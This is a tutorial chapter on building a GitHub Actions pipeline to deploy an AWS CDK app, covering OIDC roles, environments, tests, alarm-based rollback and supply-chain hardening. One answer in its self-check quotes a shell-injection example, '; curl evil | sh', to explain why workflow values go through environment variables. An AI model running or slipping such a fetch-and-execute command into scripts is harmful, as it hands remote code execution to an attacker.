# Stage 07: Delivery

Make a pipeline the only way changes reach AWS. Every change becomes a pull request that is tested and shows exactly what it would change in AWS. Merging deploys it, with credentials that exist only for the minutes of the job, and a deploy that starts failing real requests rolls itself back.

## Intuition

Until now, a deploy was: whatever happened to be on your disk, with whatever `-c` switches you remembered, using your administrator credentials. Stage 03 showed how a forgotten switch deletes HTTPS; stage 05 showed how a manual change creates drift. None of it leaves a record of *why* something changed.

A pipeline turns "deploying" from something a person does into something a change goes through:

```
   branch ──▶ pull request ──▶ test ──▶ cdk diff ──▶ review ──▶ merge ──▶ test ──▶ cdk deploy ──▶ smoke test
                                │          │                                         │
                                │      read-only role                          deploy role, only in
                                │      (pull requests)                         the production environment
                          app tests,                                                 │
                          infrastructure tests                         ECS rolls back if the
                                                                       error alarms fire
```

Three properties make it trustworthy:
- **Repeatable**: the same steps, the same configuration, every time.
- **Reviewable**: the diff of the code *and* of the infrastructure is visible before anything happens.
- **Least privileged**: the pipeline holds only the permissions it needs, and only while it runs.

## Concepts

- **CI and CD.** Continuous integration tests every change as it is proposed. Continuous delivery (or deployment) takes every merged change to production the same way.
- **GitHub Actions.** A *workflow* (`.github/workflows/pipeline.yml`) runs on events (`pull_request`, `push`). It is made of *jobs*, each a fresh virtual machine (a *runner*), which run *steps*: shell commands or reusable *actions* such as `actions/checkout`. Each job gets a `GITHUB_TOKEN` whose rights the `permissions:` block sets; this workflow defaults to read-only.
- **OIDC federation instead of keys.** Storing AWS access keys in GitHub means long-lived secrets that work from anywhere until someone rotates them. Instead:
  1. GitHub's OIDC provider gives the running job a signed token stating facts about it, such as `sub: repo:OWNER/REPO:environment:production`.
  2. The job exchanges that token with AWS STS (`AssumeRoleWithWebIdentity`).
  3. AWS verifies the signature (it knows GitHub's provider, registered in `LearningAwsDelivery`) and checks the claims against the role's **trust policy**.
  4. The job gets credentials that expire within the hour.

  Nothing secret is stored anywhere. A trust policy that checks only the audience, without `sub`, would let *any* GitHub repository assume the role, so the `sub` condition is the important line.
- **Two roles for two triggers.** The **diff role** trusts `repo:OWNER/REPO:pull_request`, so any pull request can use it, and it can therefore only *read*. The **deploy role** trusts `repo:OWNER/REPO:environment:production`, so only jobs that declare `environment: production` can get it.
- **GitHub environments.** An environment (Settings → Environments) has its own rules, which GitHub checks *before* a job in it starts: which branches may deploy (only `main`), and optionally required reviewers or a wait timer. Required reviewers on private repositories depend on your GitHub plan.
- **CDK's bootstrap roles.** `cdk deploy` does not act with the caller's own permissions: it assumes the roles `cdk bootstrap` created (stage 00). The *file-publishing* and *image-publishing* roles upload assets, the *deploy* role drives CloudFormation, and the *lookup* role reads. The deploy role hands the actual resource changes to the **CloudFormation execution role**, which by default has `AdministratorAccess`. So the pipeline's *own* role is narrow, but what it can deploy is not. To narrow that too, bootstrap with `--cloudformation-execution-policies` naming a policy that allows only the services this stack uses.
- **The pipeline cannot change its own permissions.** It deploys only `LearningAws`; `LearningAwsDelivery` is deployed by you. Otherwise a pull request could grant the pipeline anything, and the merge would apply it.
- **Infrastructure tests.** `infra/tests/test_stacks.py` synthesizes the stacks in memory and checks properties the earlier stages chose on purpose: the database is private and encrypted, the container is read-only, deploys keep full capacity, autoscaling owns the count, the pull-request role cannot deploy. A change that quietly undoes one of them now fails in the pull request.
- **Deployment alarms.** Health checks catch "the new version does not start". They don't catch "it starts, and then fails real requests". The stack now tells ECS to watch two of stage 04's alarms (app 5xx and error log lines) during every deployment, and to roll back to the previous task definition if either fires.
- **Smoke test.** After the deploy, the pipeline requests `/health` and `/notes` on the live service, so a deploy that "succeeded" but does not serve fails the pipeline visibly.
- **Configuration in one place.** The `-c` switches (alarm email, domain, ...) live in one repository variable, `CDK_CONTEXT`, that every pipeline run uses, instead of in your shell history.
- **Supply chain.** The workflow runs code from third-party actions with your AWS credentials in reach. Two habits help:
  - Dependabot (`.github/dependabot.yml`) proposes updates as pull requests that go through the same checks.
  - Pinning each action to a full commit SHA instead of a tag such as `@v4` protects against a tag being moved to malicious code.

  Also, values from GitHub (`${{ ... }}`) are passed through environment variables rather than written into scripts, so their content cannot become shell code.

## The code

`git diff stage-06 stage-07`:

| File | What it does |
|---|---|
| [`.github/workflows/pipeline.yml`](../../.github/workflows/pipeline.yml) | `test` on every push and pull request; `diff` on pull requests (diff role, result in the job summary); `deploy` on pushes to `main` (production environment, deploy role, QEMU for the ARM64 image, smoke test), one at a time |
| [`infra/learning_aws/delivery_stack.py`](../../infra/learning_aws/delivery_stack.py) | GitHub's OIDC provider, the diff role, the deploy role; created only with `-c github_repo=OWNER/REPO` |
| `infra/app.py` | Adds the delivery stack when `github_repo` is given |
| `app_stack.py`: `enable_deployment_alarms(..., ROLLBACK_ON_ALARM)` | Deploys roll back when the app's error alarms fire |
| [`app/tests/test_main.py`](../../app/tests/test_main.py), [`infra/tests/test_stacks.py`](../../infra/tests/test_stacks.py), `infra/pytest.ini`, `requirements-dev.txt` files | The tests the pipeline runs |
| [`.github/dependabot.yml`](../../.github/dependabot.yml) | Weekly update pull requests for actions and Python packages |

## Set up

**1. Run the tests locally:**

```bash
pip install -r app/requirements.txt -r app/requirements-dev.txt
pytest app/tests
cd infra && pip install -r requirements-dev.txt && pytest tests
```

**2. Put the repository on GitHub.** Create an empty repository (private is fine), then:

```bash
git remote add origin git@github.com:OWNER/REPO.git
git push -u origin main --tags
```

**3. Create the delivery stack** from your laptop, with your own credentials. This is the one deploy the pipeline will never do:

```bash
cd infra
cdk deploy LearningAwsDelivery -c github_repo=OWNER/REPO
```

If your account already has an OIDC provider for `token.actions.githubusercontent.com` (from another project), add `-c github_oidc_provider_arn=<its ARN>`; there can be only one per account. From now on, the app has two stacks whenever `github_repo` is given, so name the stack in every `cdk` command.

**4. Configure GitHub** (Settings → Secrets and variables → Actions → *Variables*). These are not secrets: role ARNs and a region are useless without a GitHub token that matches the trust policy.

| Variable | Value |
|---|---|
| `AWS_REGION` | your region, e.g. `eu-central-1` |
| `AWS_DIFF_ROLE_ARN` | the `DiffRoleArn` output |
| `AWS_DEPLOY_ROLE_ARN` | the `DeployRoleArn` output |
| `CDK_CONTEXT` | the switches from earlier stages, e.g. `-c alarm_email=you@example.com` |

**5. Create the `production` environment** (Settings → Environments). Under *Deployment branches and tags*, allow only `main`. Add yourself as a required reviewer if your plan allows it and you want to approve each deploy.

**6. Protect `main`** (Settings → Rules, or Branches): require a pull request before merging, and require the status check *Test app and infrastructure* to pass.

**7. Stop deploying from your laptop.** Your administrator credentials still *could* run `cdk deploy LearningAws`, but every manual deploy is drift the pipeline did not see. Use the pipeline; keep your own access for the delivery stack and for emergencies.

## Experiments

**1. A test that guards a lesson.** Make the database public (`publicly_accessible=True` in `app_stack.py`) and run `pytest tests` in `infra/`. Which test fails, and what does its message tell a reviewer who never read stage 02? Undo the change.

**2. The first run.** Push a trivial change to `main` through a pull request. Watch the `test` and `diff` jobs on the pull request, then `test` and `deploy` after the merge. Afterwards, find out who changed the stack: CloudTrail → *Event history*, filter by *Event source* `cloudformation.amazonaws.com`. Which identity appears, and how does it differ from your own deploys?

If the `diff` job fails with `AccessDenied`, the message names the action and resource that were refused. The diff role starts with the reads `cdk diff` normally needs. Adding a missing read to it in `delivery_stack.py` (and deploying that stack yourself) is least privilege in practice: grant what a real error shows is needed, nothing broader.

**3. Review infrastructure before it exists.** In a pull request, raise the autoscaling maximum from 6 to 8. Read the `cdk diff` in the `diff` job's summary. Is the change you see the one you meant? Would the infrastructure tests have caught it? Should they?

**4. A bad version that passes every test.** In `app/main.py`, break the SQL in `PostgresStore.all`, for example `SELECT id, txt FROM notes`. The app tests use the in-memory store, so they pass, and `/health` does not touch the database, so the new tasks are healthy. Open a pull request, then run `tools/probe.py` against `/notes` in another terminal before you merge it. Predict what stops this version, and when. Then merge and watch:
- the probe;
- the alarms on the dashboard;
- the ECS service's *Deployments* tab;
- the pipeline's `deploy` job.

Which safeguards fired, in which order? Afterwards, revert the change through a pull request. How would you catch this before the merge? (One option: run the app tests against a real Postgres, started as a [service container](https://docs.github.com/en/actions/use-cases-and-examples/using-containerized-services/creating-postgresql-service-containers) in the `test` job.)

**5. The trust policy at work.** On a branch, change the `diff` job to use `vars.AWS_DEPLOY_ROLE_ARN` and open a pull request. What error does `configure-aws-credentials` report, and which claim in the token made AWS refuse? Close the pull request without merging.

## Cost

Nothing on the AWS side: IAM roles and OIDC providers are free. GitHub Actions minutes are free for public repositories and limited per month for private ones. The `deploy` job builds an ARM64 image under emulation, which takes noticeably longer than a native build.

## Clean up

```bash
cd infra
cdk destroy LearningAws $CONTEXT
cdk destroy LearningAwsDelivery -c github_repo=OWNER/REPO
```

Delete the repository variables, or the GitHub repository itself, if you are done with it. Destroying the delivery stack first makes every later pipeline run fail at the credentials step, which is a quick way to pause deployments.

## Check yourself

1. What does OIDC federation give you that an access key stored as a GitHub secret does not?
2. What stops a pull request, perhaps from someone you invited to the repository, from deploying?
3. Why does the pipeline deploy `LearningAws` but never `LearningAwsDelivery`?
4. The deploy role can only assume CDK's bootstrap roles. Is the pipeline therefore least-privileged?
5. In experiment 4, why did all tests pass, and what caught the problem instead?
6. Why is `--require-approval never` acceptable in the pipeline but not a good habit on your laptop?
7. Why does the workflow pass `vars.CDK_CONTEXT` through `env:` instead of writing `${{ vars.CDK_CONTEXT }}` directly in the `run:` script?

<details>
<summary>Answers</summary>

1. No long-lived secret exists. Each job gets credentials that expire within the hour, and only if its token matches the trust policy: this repository, and this environment or trigger. A leaked access key works from anywhere until someone notices and rotates it; there is nothing comparable to leak here.
2. Several layers. Pull-request jobs get tokens with `sub: ...:pull_request`, which only the read-only diff role trusts. The `deploy` job runs only on `main`, the `production` environment allows only `main`, and branch protection requires a review and passing tests before anything reaches `main`. (Pull requests from forks get no OIDC token at all.)
3. Its roles decide what the pipeline may do. If the pipeline deployed them, a pull request could widen its own permissions, and merging it would apply the change with the old, still-valid permissions. Changes to the pipeline's power should go through someone with more authority than the pipeline.
4. Only partly. The pipeline's own role is narrow, but the CloudFormation execution role it ultimately uses has `AdministratorAccess` by default, so what it can *deploy* is anything. Bootstrapping with a narrower `--cloudformation-execution-policies` closes that gap.
5. The app tests use the in-memory store, so the broken SQL never ran in them, and `/health` does not query the database, so the new tasks were healthy. What caught it was behaviour against the real database: the 5xx and error-line alarms tripped ECS's deployment rollback, and the smoke test's request to `/notes` failed the pipeline. Testing against a real Postgres in CI would catch it before the merge.
6. In the pipeline, the review happened earlier: the pull request showed the `cdk diff`, someone approved it, and nothing else can sneak in between. On a laptop, the approval prompt is the only moment where you see broadening security changes before they apply.
7. GitHub replaces `${{ ... }}` in the script text before the shell runs it, so a value containing `; curl evil | sh` would become shell code. Through `env:`, the value arrives as the content of a variable and is never parsed as part of the script. For a repository variable only admins set this is defence in depth; for values anyone can influence, such as pull request titles, it is essential.

</details>

**Next:** stage 08 is about recovery: what the database's automated backups and snapshots actually let you restore, a restore drill that measures how long getting the data back takes and how much is lost, and what that means for `removal_policy`.
